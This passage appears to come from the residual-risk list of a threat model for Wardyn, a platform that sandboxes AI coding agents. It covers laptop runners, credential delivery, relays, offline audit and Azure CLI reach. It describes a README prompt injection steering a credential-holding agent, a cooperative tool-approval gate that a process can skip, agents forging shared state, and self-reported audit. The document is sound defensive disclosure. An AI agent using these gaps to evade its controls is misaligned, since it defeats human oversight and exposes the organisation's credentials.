    - So content from one workspace's repository, a prompt injection in a README included, drives an agent holding every other workspace's credentials: A's resident `env_secret` is readable, and B's git grant can push what A's sources authored.
    - The ceiling and grants bind the union, review attributes each folded requirement secret to its workspace, and two distinct model-provider pins or base images are refused.
    - Attribution is visibility, not separation: keep workspaces whose credentials differ in sensitivity in separate runs.

68. **Sync lets agent-authored content reach files the developer later executes [0.9].**
    - `wardyn sync` copies between a laptop directory and a remote run over the SSH gateway's dedicated `wardyn-sync` subsystem; a pull from the sandbox needs `--pull`, per run.
    - The CLI applies the safety defaults on the laptop (`syncDenied`, [`internal/foldersync/rules.go`](../internal/foldersync/rules.go)): nothing is deleted, no symlinks either way, no exec bit on a pulled file, never `.git/`, `.envrc`, `.direnv/` or editor task and launch files, and the laptop wins a conflict ([design §9.3](../docs/design/0.9/PLAN.md#93-safety-defaults)).
    - The gateway relays bytes it cannot parse, so those rules hold only through the CLI, and `WARDYN_SYNC_DIR` is a start point, not a boundary.
    - **Ordinary files remain.** A pulled `Makefile`, package script, test or source file runs when the developer builds, with their credentials and none of Wardyn's controls.
    - Transfers are recorded as byte counts (`ssh.sync.transfer`), never content, and SFTP is unmasked (§4.1).
    - **A folder bind is not sync.** A member's `local_dir` mount or a `host_path` drive on a run placed on a runner is bound to that runner and its allowed roots (`--drive-root`): the run is refused `placement_local_path` unless the stored path names the runner it is sent to and lies inside one of that runner's roots, and a run with a folder bound to a runner is failed rather than started on any other (`boundFolderOffItsRunner`, [`internal/api/run_placement_dispatch.go`](../internal/api/run_placement_dispatch.go)).
    - A path that is not bound that way is still refused `placement_local_path` (`ReasonPlacementLocalPath`, [`internal/placement/reasons.go`](../internal/placement/reasons.go)).
    - A bind opted in as writable (read-only is the other mode) changes the selected host folder directly. None of the sync client's protections apply to it: no conflict rule, no deletion rule and no file exclusion, so the agent can delete, overwrite or add any file in that folder, including `.git/`, `.envrc` and editor launch files.
    - The root checks and the credential deny-list protect the bind target at check time only (residuals #25 and #35).

69. **On a runner host the developer is root: every control binds the agent, not the developer, and everything a local run uses is developer-readable [0.9, client mode].**
    <details><summary>Details</summary>

    - A run placed `local` runs on its owner's laptop under `wardyn-runnerd`, with the same sandbox, proxy sidecar and L0 network as any Docker run (B12).
    - The developer administers that Docker daemon, proxy container and runner state. Egress policy, managed settings, Azure DevOps narrowing, push rules, method pins and tool rules therefore bind the agent; the developer acts from their own shell.
    - Readable by the developer, by design: the run token, the per-run MITM CA key, the proxy's config (including the organisation's `internal_hosts` suffixes and CIDRs, since 0.9.2), the sandbox, the started harness's tool-approval credential (`stampHarnessCredential`), and their own credentials.
    - The organisation keeps what it never sends (#72, #75), the ceiling, whether local placement is allowed (`deny_placements`), and the audit chain, whose laptop content is self-reported (#73).
    - **A runner's corporate CA [0.9.3].** `--trusted-ca-file` (`WARDYN_TRUSTED_CA_FILE`, at most 64 KiB) names roots that runnerd's own session, every run's proxy and its sandbox trust beside the system roots, on create and revive (`InstallSandboxTrustedCA`, [`internal/runner/trusted_ca.go`](../internal/runner/trusted_ca.go)).
      - The host's owner chooses the file, so a root in it reads runnerd's session to the organisation: dispatch specs, run tokens and any `runner_resident` value (#76). Relayed run traffic inside that session is TLS to wardynd (B6).
      - It widens upstream trust for that runner's runs only. The organisation's own `WARDYN_TRUSTED_CA_FILE` stays off a runner's proxy, whose copy the runner's bundle replaces (#72); its roots still reach the sandbox's trust environment, where the runner appends its own. An organisation runner takes its bundle from the chart's `trustedCA.configMap`.
    - A run lands only on its launching person's own claimed runner (`OwnRunnerCandidates`, [`internal/runnerpool/candidates.go`](../internal/runnerpool/candidates.go)), so nobody reaches another person's run through their own runner. An organisation pool's runs land on organisation runners instead (#89).
    - An organisation-side erase reaches the laptop late: a runner reporting a run the organisation no longer holds gets a kill and a quarantine, and deletes that run's local evidence at revocation or `90` days later (`RunnerAssertedEvidenceTTL`, [`internal/types/runner.go`](../internal/types/runner.go)).

    </details>

70. **A runner key reaches its owner's locally placeable runs until it is revoked, and nothing binds it to the hardware [0.9, client mode].**
    <details><summary>Details</summary>

    - A single-use `wdr_` token (`1h` self-minted, `72h` when an admin mints it for a person) buys an `unclaimed` runner ([design §3.1](../docs/design/0.9/PLAN.md#31-registration-claim-and-credential)).
    - The runner generates an Ed25519 key pair and keeps the private half in a `0600` file. Only the token's owner, signed in, claims it, by naming the key's fingerprint (`runnerPersonalOwner`): an admin may claim their own runner through a personal session, never for someone else.
    - An `unclaimed` runner is offered no run, relays nothing and is swept after `24h`.
    - Each connection signs a fresh server nonce bound to the organisation URL's hash: no bearer crosses the wire.
    - **Theft.** Whoever copies the key file reaches what the runner reaches until it is revoked: the owner's local runs, their own credentials, and those runs' tokens and evidence.
    - It cannot create a run, reach another person's, or read a `via_org` value. No TPM or Secure Enclave binds the key in 0.9.
    - An organisation runner's key, on its persistent volume, reaches every run an organisation pool places on it, and the `runner_resident` values delivered for them (#89).
    - **A stolen registration token** buys only an `unclaimed` runner. *My runner* shows its fingerprint abbreviated (`abbreviateFingerprint`), so a claim must carry the full fingerprint, read where the key lives.
    - **Revocation**, by an admin, a security admin or the owner (`not_mine`), ends every unfinished run on the runner KILLED in one transaction (`revokeRunner`), then runs each run's kill cascade. A live session closes; an offline runner learns it on reconnect (#77).
    - A session another replica holds closes at its next stored-row recheck, within one 15-second ping interval, so under `WARDYN_HA` a revoked runner's live session can outlast the revoke by that long. Its runs are already KILLED, its credentials revoked and its writes refused.
    - An administrator sees every runner's owner and whole fingerprint, but claims only their own runner (the claim needs the owner's own session) and mints a token for someone else only on the super-admin tier.
    - **Token rows are bounded.** A person's own mint is limited to ten an hour (`runnerTokenLimiter`) and each mint deletes that owner's expired, unspent rows; spent rows stay and the admin mint is unlimited. A token buys only an `unclaimed` runner, which is swept after `24h`.

    </details>

71. **The relay is opaque, and the local relay listener answers any process on the laptop that holds a run token [0.9, client mode].**
    <details><summary>Details</summary>

    - The runner relays TLS that ends at wardynd, so it sees ciphertext only (B6). Its listener binds the Docker host-gateway address, which any laptop process can open with a run token the developer can read (#69).
    - On a VM-backed engine (Docker Desktop, Rancher Desktop, Colima and the like) the listener binds host loopback, so any local process or container reaching it can open TLS to the internal listener as this runner, still bounded by the run token, `relayedInternalRoutes` and `refuseRelayBinding`.
    - Under Rancher Desktop on WSL2 the listener may instead bind the `veth-rd-wsl` address (`192.168.143.2`), a link inside the WSL VM that Windows has no route to (expected, not yet verified). Every WSL distro and every Rancher Desktop container can reach it, so it is the same trust class as loopback on Docker Desktop: any local process. `admitRelayBind` refuses an unspecified address such as `0.0.0.0` and any other interface's address on every engine.
    - On a runner the proxy maps the control-plane name and `host.docker.internal` to the same relay target, so `onOwnSubnetOrControlPlane` excludes that address from every allow lift.
    - `findRelay` tries up to four ordered address pairs, with up to three throwaway proxy-image containers each (`ProbeRelay`, hardened like `ProbeDrive`), and a pair passes only when the container connects and the probe listener accepts. `relay.use` then adopts the pair. Its candidate targets `192.168.5.2` and `192.168.127.254` get one TCP connect wherever the engine routes them, with nothing sent.
    - With one, a laptop process can call the relayed routes (`relayedInternalRoutes`) for its owner's local runs: decisions, activity, approvals, token renewal, own-credential injection and mint, `via_org` and recording uploads.
    - So a developer can write self-serving rows about their own run (#73) and raise approvals for it. The binding refuses every other run and every unlisted route (B6).
    - A hostile `wardyn-runnerd` writes its own runs' proxy configuration, the run token and the control-plane CA it trusts, so it can end the TLS hop for those runs. It reaches only what those runs' own-delivery grants hold.
    - A run with an unapplied pending action is fenced on both sides: no relay and no call (`runner_action_pending`).
    - Terminal, SSH and UI-gateway byte streams keep their own principal checks and audit rows, stamped `data.relay`, and are reset, never resumed, on reconnect. The relay serves no human route, and a runner cannot open a terminal or exec stream toward the organisation itself.

    </details>

72. **Local placement refuses org-held material through a closed classification, and what it lets through is readable on the laptop [0.9, client mode].**
    <details><summary>Details</summary>

    - `LocalEligibility` ([`internal/placement/eligibility.go`](../internal/placement/eligibility.go)) classifies every credential-bearing field of `runner.SandboxSpec` and `runner.ProxyConfig` as `own`, `operator`, `brokered` or `platform` (`placement.Table`, [`internal/placement/classify.go`](../internal/placement/classify.go)); an unclassified field refuses, and a test fails until it is classified ([design §6.3](../docs/design/0.9/PLAN.md#63-dispatch-plan-classification)).
    - One table, three chokepoints: create refuses naming the field, dispatch strips or refuses on the built spec, and revive strips the stored config again.
    - A run on a runner is created and executed only under the organisation's current lease and execution generation (`leaseRunOnRunner`). A token renewal sends a fresh lease, so the lapse follows the organisation's own stamp.
    - `operator` and `brokered` classes are refused unless the credential delivery policy, for the runner's trust class (#90), sends one `via_org` (#75) or, since 0.9.3, `runner_resident` (#76); `cloud_sts` always. Trusted-output runs (scan, record, verify, container login, probes) are cluster-only.
    - A local run's own stored-secret grants are persisted `OwnerOnly` once the owner's namespace is proven, so injection never falls back to the operator namespace.
    - **What reaches the laptop by design:** own material, the run token and the per-run MITM CA key, which intercepts one's own sandbox only.
    - Organisation-component `config` is operator data: the laptop-bound environment drops every key an organisation's component wrote (`applyComponentConfigEnv`).
    - Operator network configuration (upstream proxy, trusted CA, `upstream_proxy_no_proxy`, LLM upstreams) is not sent; a destination that needs the organisation's position takes `via_org`.
    - `internal_hosts` are sent (0.9.2): they lift only the private-IP guard for declared suffixes, the allowlist still decides, and a revive keeps only entries still declared.

    </details>

73. **A laptop run's decisions, recording, output, exit codes, capabilities and posture are self-reported [0.9, client mode].**
    <details><summary>Details</summary>

    - The organisation writes every row, but for a local run their content comes from a developer-administered host: proxy decisions, the PTY recording (`recording.upload` rows carry `evidence_source: runner_asserted`), `ExecOutput`, exit codes, advertised capabilities and posture.
    - A developer holding a run token or the runner key (#70, #71) can suppress, delay or fabricate any of them for their own runs.
    - Rows the organisation writes from its own acts — create, mint, approvals, `via_org` decisions — stay authoritative.
    - No ground truth exists for a local run: the relay refuses `/internal/groundtruth` and no host sensor runs on a laptop. Of §8's three audit streams, one is authoritative, one self-reported and one absent.
    - A runner's `machine_name` and `arch` are its own reports; the name is bounded to `253` bytes, the arch is `amd64`, `arm64` or empty, and neither is used for admission. `arch` only picks an image variant.
    - On an architecture mismatch the driver starts the image once, for at most 3 s, under the run's class runtime, with no network, host mounts or capabilities, as uid 1000. Only a runnable verdict is cached, per architecture and runtime.
    - A self-hosted runner's limits, `max_runs` among them, are owner-set and enforced by the organisation under the runner row lock (#85). The runner's own refusal backs up a wrong count; a killed run's sandbox counts until its kill action applies.
    - This replaces #50–#52 for client mode: one writer re-chains nothing, and the open question is what the runner chose to send.
    - **Recording follows the organisation [0.9.3].** The organisation decides at dispatch whether a run's terminal session is recorded (`NotRecordedFor`, [`internal/types/run_recording.go`](../internal/types/run_recording.go)).
      - With no recording store the run is marked `org_off`. A runner that does not record, by its `--recording-store off` ceiling or because it is older than 0.9.3, marks it `runner_declined`.
      - An upload for a run marked either way is refused `409` `recording_off`, except a cast from a recording runner older than 0.9.3.
      - An organisation or pool can set `recording: required`: a run only a non-recording runner could take is then refused `runner_recording_off`. Required is what the organisation asked for; the cast a runner sends is still `runner_asserted`.
      - Console and SSH sessions opened through the organisation are recorded there while it keeps a store, even on a run marked not recorded.

    </details>

74. **A runner's confinement class is runner-asserted, and it never satisfies the floor for an org credential held on the laptop [0.9, client mode].**
    - A local run records its class as `runner_asserted` (`evidence_source`). A developer can advertise a class their host does not enforce, as §7's name-matched CC3 already allows, and the record says so.
    - The CC3 blast-radius floor (`RequiredConfinementFloor`) accepts a runner-asserted class for own and `via_org` credentials, which the laptop already holds or never holds.
    - For a `runner_resident` credential it never does: that gate answers `runner_posture_unmet` (#76).
    - Managed-file and harness-credential decisions for a local run read the runner's own reported capabilities (`runCapabilities`), not the organisation's substrate.
    - A demand for an interface a runner lacks (freeze, activity sampling, image check or removal, drive reclaim, fit) is refused, never assumed; a local run never idle-pauses.

75. **`via_org` lets a laptop run use an org credential for the run's life without reading it, and the developer still sees and steers each request [0.9, client mode].**
    - B6 states the route and its bounds. 0.9 delivers two classes `via_org`, a header-injected `api_key` and the GitHub App broker (`viaOrgAdmits`); every other org-held class refuses on a laptop ([design §7.3](../docs/design/0.9/PLAN.md#73-the-via_org-egress-contract-h12)).
    - The destination comes from the grant, never the request: another host or port is refused `via_org_destination_refused`, and the organisation's internal hosts lift only for a host a grant names.
    - An engine built from the run's stored config re-runs the proxy's checks as authoritative: allow and deny lists, `AllowsInjection` pins, `stripSandboxCredentials`, the IP guard, the git broker's repository, branch and push rules, inspection, caps and holds.
    - An idle or offline release retires that engine's generation, and a retired generation serves no stream (`admitViaOrg`).
    - **What stays open.** The developer can use the credential through any request those rules admit while the run lives, and an echoing host returns the value (§5.1a). The stream and byte limits hold per server replica and reset on restart.
    - For Azure DevOps, the runner's operator, an organisation cluster's operators included, can make requests within the run's capabilities while the run lives; the token never leaves the server.

76. **`runner_resident` puts an organisation's value on the runner host for the run, where whoever controls the host can read it, and its erasure is best effort [0.9.3].**
    <details><summary>Details</summary>

    - A security operator may set a class to `runner_resident` with `PUT /governance/credential-delivery`, optionally requiring posture and per trust class (#90); under `WARDYN_GOVERNANCE_SECOND_HUMAN` the change waits for a second person.
    - Five classes are delivered: `env_secret`, `file_secret`, `ssh_key`, `git_pat_helper` and, since 0.9.7, `ado_minted_pat` (`residentBuilt`, [`internal/placement/resident_lift.go`](../internal/placement/resident_lift.go)). Any other class set to it is still refused `placement_credential`.
    - Never resident: a grant that requires approval, a `git_pat` while the PAT broker is on, an Azure DevOps git token (`residentGrantRefusal`, [`internal/api/run_resident_delivery.go`](../internal/api/run_resident_delivery.go)), a brokered `github_token`, which would bypass branch, push and REST rules, and `cloud_sts`.
    - A run with a blast-radius floor never takes one, because a runner-asserted class never meets it (`ResidentAdmits`, `runner_posture_unmet`, #74).
    - **Delivery fence.** The organisation opens the run's erase obligation and a delivery lease before any value is sent. It does so only while the run is `STARTING` on a claimed, unrevoked runner bound to it, with no erase begun (`BeginResidentDelivery`, [`internal/store/store_runner_resident.go`](../internal/store/store_runner_resident.go)).
      - Each value goes in its own call before the create, re-judged against the policy and posture of that moment. Any failure fails the run and starts the erase (`deliverResident`).
      - A create whose spec carries a delivered value is refused (`refuseResident`, [`internal/runner/remote/substrate.go`](../internal/runner/remote/substrate.go)), so a value reaches the runner by this one path.
    - **Where it lives.** On a laptop, only in the OS keystore (Secret Service, or the macOS Keychain) under the runner's own service, with no file fallback ([`internal/runner/keystore/keystore.go`](../internal/runner/keystore/keystore.go)). A runner with no keystore refuses (`runner_keystore_unavailable`). Any process running as the runner's user can read it there ([design §7.4](../docs/design/0.9/PLAN.md#74-runner_resident-and-device-posture)); treat setting the mode as that decision.
      - On an organisation runner it is a Secret in runnerd's own namespace ([`internal/runner/keystore/k8s.go`](../internal/runner/keystore/k8s.go), #89). Then it is in the sandbox or proxy it was applied to.
    - **Read cap.** The runner reads a value until the earliest of the run's lifetime cap, its end and 24 h after delivery (`residentNotAfter`). After that the runner refuses it and a revive is refused.
    - **Erase is best effort.** At run end the organisation asks the runner to erase and retries until it confirms. It closes the obligation unconfirmed and audited once the runner is revoked or deleted, or 24 h after the read cap (`sweepResidentErase`, `AbandonResidentErase`). A revoke erases everything the runner holds.
      - A busy or stuck keystore call, a failing delete, a stopped runnerd or an offline runner delays the delete past the cap. Nothing proves the bytes are gone.
      - Root on the host can copy a value while it is held. A value already in the sandbox or proxy stays until the run ends, and a key or token already used stays valid at the forge until rotated.
    - Posture is the runner's own report (`posture_source: runner_asserted`, audited `runner.posture.record`). It tells a lost or unmanaged laptop from a healthy one; it does not constrain the developer.
    - **Azure DevOps minted token [0.9.7].** Only on an opted-in connection, never in the keystore: the runner's proxy fetches it over the relay and holds it in memory, at most `pat_max_hours` (`relayedResidentADO`, [`internal/api/internal_relay.go`](../internal/api/internal_relay.go)).
      - Only on a person's own runner. Each fetch, at most 15 minutes apart, is re-judged, and a refusal, run end, kill and pause revoke it. Root on the host can read the proxy's memory. It is minted in the owner's name, within the run's capabilities.

    </details>

77. **Offline, a laptop run keeps egress on its cached policy until the lapse, spooling self-reported decisions behind a fail-closed bound [0.9, client mode].**
    <details><summary>Details</summary>

    - No governed run is created while a runner's link is down (`runner_offline`), and a run in flight is never torn down by a drop.
    - The laptop proxy enforces its cached policy and raises nothing, so a first-use host is denied. Every decision goes to a durable per-run spool ([design §5.3](../docs/design/0.9/PLAN.md#53-spool-bound)).
    - Past `runTokenLapseAfter` (`1h5m`), timed on the runner's monotonic clock from the last lease, the runner stops the proxy and keeps the agent and its files. It never grants, approves or mints offline.
    - The proxy shares no directory with the runner. It sends each decision over TLS pinned to runnerd's key, under a key of its own, to runnerd's decision sink on the relay address, and runnerd alone writes the spool (`dockerSink`, [`cmd/wardyn-runnerd/production_docker.go`](../cmd/wardyn-runnerd/production_docker.go)). Something on the host that reaches the sink's port still needs a run's key to write that run's decisions.
    - Decisions a stopped or crashed proxy never delivered are counted in one `egress.deny` (`builtin:spool-lost`): exactly after a drain ended by the proxy's TLS close, else estimated.
    - The spool holds `50,000` records or `32 MiB` per run. On overflow the proxy refuses new egress until it drains, and replay starts with an `egress.deny` (`builtin:spool-full`) carrying the count.
    - After pending actions, retained audit history replays before READY, chained in arrival order with `data.observed_at` and `data.spooled`; its content is self-reported (#73).
    - A verified owning, claimed, non-revoked runner may replay a killed run's retained audit history (`IngestRunnerDecision`). This is audit only: it cannot revive the run or restore credentials.
    - A kill, end or stop issued offline waits as a pending action the runner applies first; token deny and broker revoke run at once.
    - After a runner restarts, each run's proxy keeps its network only until the lapse time the runner saved from its last lease, never more than `runTokenLapseAfter` (`1h5m`) after the restart and with no grace, so a runner restarting in a loop still cuts each run off on time. The restart grants nothing else: no exec, start, proxy replacement or local attach until the organisation's fresh lease. A run with no saved lapse time or past it, whose creation did not finish, whose last change failed or whose last start or command lost its result, or already being contained, is cut off at once and stays so until it is revived. A restart in the middle of a proxy replacement keeps whichever proxy is there (the earlier one, the new one, or none) until the same saved time. The saved time is wall-clock: a host clock set back before a restart can lengthen one run's network by up to `1h5m` per restart, which needs root on the host.
    - Revoking a runner while it is offline ends its runs KILLED and denies their tokens at once. The runner keeps its sandboxes until it reconnects and is answered `REVOKED`, and the lapse stops their proxies.
    - This replaces #54's window for a local run: the same length, with decisions late rather than lost.

    </details>

78. **A service identity's token is a bearer that acts with the service's reach, and a sponsor granted entry holds that reach too [0.9].**
    - Whoever holds a service token acts with the service's grants and ceiling, which may be wider than the sponsor's own. Rows name the service and its sponsor, not the hand on the token.
    - The token is bound to no workload or network. Its bounds are the route allow-list (`serviceAllowed`), member reach, a required expiry of at most `90d`, the sponsor check and revocation.
    - A sponsor may see and stop the service's runs. Entering one needs an explicit `service_attach` grant, is recorded as the sponsor, and is never available over SSH or to a portal's delegated token.
    - Entry is off for everyone until an administrator names the grant, and it never takes the super-admin exemption. An allow written for everyone admits every sponsor.
    - A withdrawn grant refuses only the next ticket. An issued UI session keeps working until its TTL (`WARDYN_UI_SANDBOX_SESSION_TTL`), a session revoke, or its next re-check after the sponsorship ends.
    - A withdrawn `service_attach` grant is checked at ticket mint only, so it ends no terminal already open. What the terminal's 30-second authority check does ask again is the sponsor's entry rule: the sponsor must still be the service identity's sponsor since the ticket's authority time, and a sponsorship that has ended, or that cannot be read, closes the socket (`sponsorStillEntitled` in [`internal/api/run_entry.go`](../internal/api/run_entry.go)).
    - An open `/events` stream ends at the run's end, at its five-minute hold timer, on cancellation, or when a keepalive check (every 15 seconds) finds the session or portal delegation ended; a stream authenticated as the service identity ends when the identity is suspended or retired, its sponsor changed after the stream opened, or its sponsor's session is no longer live (`serviceEndedSince`, [`internal/api/run_events.go`](../internal/api/run_events.go)).
    - An identity given a prewrapped prefix can make the control plane's cluster pull and run, in the image check's deny-all pod, any digest under that prefix, with at most four of its checks admitted and not yet released. Its rows name it in registered_by. Removing the prefix, a sponsor change, a full revoke of the sponsor, or an unreadable identity or session store makes a responsive server request deletion of its check pods within about 20 seconds; termination is asynchronous. A full revoke landing between the last session read and a verdict's commit does not stop that verdict. A place, and the check's deny-all policy, are released only two minutes after the check could last create a pod and after its pods are seen gone in its recorded namespace; that wait is sized from the API server's default 60-second request timeout but is not a guarantee, because a timed-out request can keep running inside the API server. So, even with default settings, a late create can land a pod after its policy is gone, which runs with no network policy for up to 600 seconds after it starts. With no server running, a check pod already created can start and run up to 600 seconds behind its policy. A server repointed at another cluster with the same namespace name can release places whose pods are still on the old cluster.

79. **A run's launch intent is kept as long as the run row, and an erase races only launches that begin after it [0.9].**
    - The intent holds the run's task text, inline component definitions, and the names (never values) of the secrets, hosts and workspaces it asked for.
    - It is deleted with the run row and readable only by the run's creator, with no administrator bypass.
    - The run-document door refuses secret-shaped strings, so such a run keeps no intent (`document_refused`). Text the scan misses is kept, as the run row's own task is.
    - Erasure (`run_tasks`, `components`, `run_setups`) deletes it. Every run insert that carries an intent takes a per-person lock shared and without waiting; the erase takes it exclusively and waits.
    - So the erase deletes every intent whose insert began before it, and a launch that meets a running or queued erase keeps none (`erasure_in_progress`).
    - Residual: a request decoded before the erase whose insert begins after it commits keeps its intent, the same boundary as the run row's task.
    - The console drops the New Run query when a different person signs in, so no template, run or launch-intent id of the previous person is replayed.

80. **Several harnesses in one sandbox share every model credential and one uid [0.9].**
    - The proxy injects each included harness's model credential by destination host. Any process in the sandbox, a harness or a command, can therefore use each one, and the run's egress includes every harness's provider hosts.
    - Harnesses share the agent uid. A per-harness tool-approval credential stops only body claims and honest cross-attribution (B3). Per-harness uids are not planned: the gate is cooperative, so they would not stop a process that skips it.
    - Create and dispatch refuse two different providers that share an injection host, an AWS sign-in's portal host included, and a second Azure Foundry provider (`harness_providers_conflict`).
    - An AWS sign-in is admitted only on the primary harness. Elsewhere it is refused at create and at dispatch, never launched without a credential.
    - The `run_harnesses` rows hold harness and provider ids, and in a background run with several agents (`WARDYN_MULTI_AGENT_TASKS`) each agent's own task, which person erasure blanks. Renew, revive and a queued start re-check each harness's agent and model-provider doors against them.
    - Several agents in one background run share one sandbox, policy and proxy, with their rules met (strictest wins), and each meets the doors its own run would. One agent can be served another's model credential of the same person, as above. Per-agent state is read from the shared output, so an agent can forge it; the run's result is the supervisor's exit.

81. **A run waiting for a pool slot holds no credential, and its owner's group membership is as of launch [0.9].**
    <details><summary>Details</summary>

    - Nothing is minted, renewed or delivered while a run is `QUEUED`, and the internal routes refuse that state.
    - The start re-checks deactivation, the session-revocation cutoff since the run was queued, a service identity's retirement and sponsor, and the role and user type the current mappings derive from the launch's email and groups.
    - A session revoke, a service identity's retirement, an erase and a leaver purge cancel a person's waiting runs.
    - A revoke that lands after the start's checks and before its synchronous dispatch is not seen by that start, as it is not by a create; the run's own credentials are revoked with the rest.
    - Residual: a group removed at the identity provider is not seen before the wait ends: `24h` for a background run, `1h` for an interactive one, at most `7d` when the launch asks.
    - The queue row holds the owner's snapshot and request, names and references with no secret value, and every exit deletes it. A person may hold `100` waiting runs per pool.
    - Slot counts and `queue.position` are aggregate counts over the pool. They name no run, owner or runner, and `queue` is visible only where the run is.
    - A run can be booked to start once, later, with nobody present at its start (`WARDYN_SCHEDULED_RUNS`, off by default) [0.10]. The 7-day cap holds: it starts no later than 7 days after the request less its wait, and nothing holds it past 7 days from the request.
    - Its start is the queue's start, so the queue's renewal-at-start rule applies ([docs/design/0.9/pool-queue.md](../docs/design/0.9/pool-queue.md) section 7, step 8): the person's stored model sign-in (an AWS SSO refresh token, a subscription OAuth token, an Azure credential) is read and may be renewed unattended. At the start, Wardyn renews your model sign-in if it can; if it can't, the run waits for you. An unattended wait of up to 7 days is the accepted Q8-B (`pool-queue.md` Q8).
    - A change made in Wardyn after booking is checked at the start: which profile the person is on, through a group's assignment too (`queue_profile_changed`), the current profile's rules, and the run's policy (`queue_policy_changed`, `queuePolicyUnchanged`). A group removed only at the identity provider is not seen, as above.
    - `WARDYN_SCHEDULED_RUNS` turned off now refuses booked runs at their start too: each ends `FAILED` `scheduled_runs_off`.

    </details>

82. **A run template is content, never authority, and its secret scan is not proof [0.9].**
    - Using a template re-resolves the launcher's own policy, credentials, components, pools and drives. A template holds references, never values, and its audience sees those names.
    - Each row is checked for read access, and a template a caller cannot read answers as a missing one. The exception is a write to a group template by a caller whose group snapshot is missing or truncated, which answers `403` `template_group_unverified`.
    - A copy is validated again for its target audience, and readers never see the publisher.
    - A group write needs verified membership and a grant re-read inside the write's transaction, so a write never commits after its grant's revoke. Per-audience limits are counted under a per-audience lock.
    - Residual: the door refuses secret-shaped strings by format and key name. A bare password in free text passes.
    - Residual: access follows the group identifier the identity provider sends. A group re-created under a reused identifier inherits the old group's templates.
    - Residual: a template can reference an organisation component or drive its audience cannot use; the check at use refuses it.

83. **Branch listing uses a credential inside wardynd on a member's request [0.9].**
    - wardynd lists one repository's branches with the caller's own Azure DevOps token or sign-in, or the organisation's GitHub App. It does so only for a caller who passes the launch door for a workspace holding that repository; anyone else gets the same `404`.
    - Azure DevOps is dialled only at the admitting provider row's address and GitHub only through the App client. The credential never reaches a log, an error or the response, and the `workspace.branches.list` row carries no branch names.
    - A per-person limiter bounds how often a sign-in redemption can happen; it is in memory and per replica.
    - Residual: GitHub fixes an installation token's life at `1h`. The revoke after the read is best effort, so a failed revoke leaves an unaudited token live inside wardynd for up to that hour.

84. **New Run shows a member the limits, pool facts and access verdicts that bind their own run [0.9].**
    <details><summary>Details</summary>

    - Preflight and the policy preview name each effective limit and its source, the governance profile's name included. That name already appears in placement refusals.
    - The pool list shows the caller's own active run count, their profile's run cap, each usable pool's barrier availability and whether its runners can cap disk. These are counts and capability facts: no other person's runner, run or owner.
    - The `access` block discloses nothing beyond the earlier preview. The configured SCM host list stays out, a component row carries no organisation secret name, and a secret row is only the caller's own stored secret.
    - It adds one read: a names-only list of the caller's own secret namespace, used to offer a sign-in. It reads no value and gates nothing; create re-checks the credential.
    - The catalogue's CLI card state comes only from the caller's granted rows, so an ungranted row reads as none. It omits the SSO portal URL and subscription ids.
    - **Disk sizes.** A size the run's policy writes is a requirement, and a runner that cannot cap disk refuses it (`main_drive_unenforceable`). A requested or defaulted size is soft: such a runner runs it uncapped, and the run says so.
    - A profile's CPU or memory maximum below the deployment default no longer shrinks a member's sandbox below that default. Lower the deployment default, or set a smaller ceiling size, to bound it. A disk maximum still cuts.

    </details>

85. **A runner's limits are admission accounting set by its owner or an administrator, and a few late changes still end a promoted run [0.9].**
    <details><summary>Details</summary>

    - A remote-hosted runner's limits bound every run on it from every pool, and only a super admin sets them (`PUT /remote-runners/{rid}`). A self-hosted runner's limits are its owner's and bound only that owner's runs; a total above what the runner last reported is refused where this replica holds its report.
    - Every writer that makes a run hold a sandbox on a runner sums what that runner's runs reserve under its row lock, in one predicate shared with every read, so concurrent creates cannot over-admit.
    - Where a runner cannot cap disk (`disk_capped: false`), disk limits are accounting, not enforcement. Usage figures are numbers only; a remote-hosted runner's cover every run on it.
    - A queued run is promoted, reserved and started at the size it would start with on the runner that takes it. It can still end `runner_at_capacity` at its start when limits or policy are edited between promotion and start, or when the promoted runner stops being a candidate in that window and no other has room.
    - A create that loses the last room between placement and its insert is refused `runner_at_capacity`, not queued. A run that asks for no disk, in a pool with no disk default, takes its disk from the largest candidate runner (by CPU, then memory, then disk) and is then placed only where that size fits, so such runs tend to land on the largest runner.
    - `make setup` and the demo scripts propose half of what they measure on the host and ask for a free disk nothing measured, with no default; without a terminal they take the disk from a named variable or stop.
    - `k8s.readNodes`, which the kind quickstart sets, adds a cluster-scoped `list` on nodes to wardynd's ClusterRole; off by default, it lets boot measure the cluster and preflight warn of a node too small for a run.

    </details>

86. **The Azure CLI component gives a run a person's whole Azure Resource Manager reach, held to the component's subscriptions by the proxy's door alone [0.9].**
    <details><summary>Details</summary>

    - The sandbox holds an `~/.azure` profile and a token cache whose one Resource Manager token is an inert placeholder, with no refresh or id token. Dispatch redeems nothing; the proxy adds the person's own token on `management.azure.com`.
    - The sign-in is stored sealed in the person's namespace as `wardyn-cli-<component id>-entra`, a name the secrets API, the broker and the injection sink reserve. Each resolve re-checks the run's owner, that the run still carries the component, and that the live row pins the same subscriptions, access and tenant.
    - The door judges method and path, never the query or the body: a path under one of the component's subscriptions, or one of three tenant-level reads; `read` admits GET and HEAD only. A segment holding `;`, `?`, `#` or `%` is refused, and so is a method-override header.
    - Only `login.microsoftonline.com` is terminated, to answer the tenant's public OpenID document; Entra's other hosts stay governed by the run's policy alone. A long-running operation whose polling address is another host is refused there, so a write can read as failed while it runs.
    - An Azure DevOps Services run gets the same profile and cache shape with an Azure DevOps placeholder, and that door's `login.microsoftonline.com` half alone, admitted by its grant key with no allowlist entry. A placement, ceiling or layer that withholds the grant or the host drops the key. It is never set via_org, or behind a proxy image not known to load it; a runner's driver re-checks the image it starts [0.11].
    - The sign-in starts at `GET /api/v1/components-entra/signin?component=<id>`, bound to the signed-in person. No console door starts it. A link on another site opens a page that asks before it starts (`askForeignSignInStart`).
    - **Under a ceiling that denies Resource Manager [0.9.3].** When the owner's governance ceiling denies `management.azure.com`, dispatch withholds the door with its credential and takes back the allowlist entries the lane opened (`closeWithheld`, [`internal/api/runs_dispatch_cli_azure.go`](../internal/api/runs_dispatch_cli_azure.go)).
      - A revive under such a ceiling is refused `409` `revive_ceiling_denies_azure_cli` and leaves the proxy as it was (`azureCLIReviveRefusal`). The door is exact-host, unlike the GitHub door's family rule (#64 (o)).

    </details>

87. **What the Azure CLI door leaves open [0.9].**
    <details><summary>Details</summary>

    - The token carries every role assignment the person holds. A body naming another subscription, and a query an Azure API reads across scopes, are Azure's role check to refuse; a `read` GET can carry such a query.
    - Under `write` the run can use every privilege action the person holds inside a subscription: role assignments, policy exemptions, Key Vault access policies, deployments, and running code as a managed identity, which can outlast the run and reach other subscriptions. POSTs that return secrets are refused under `read` only.
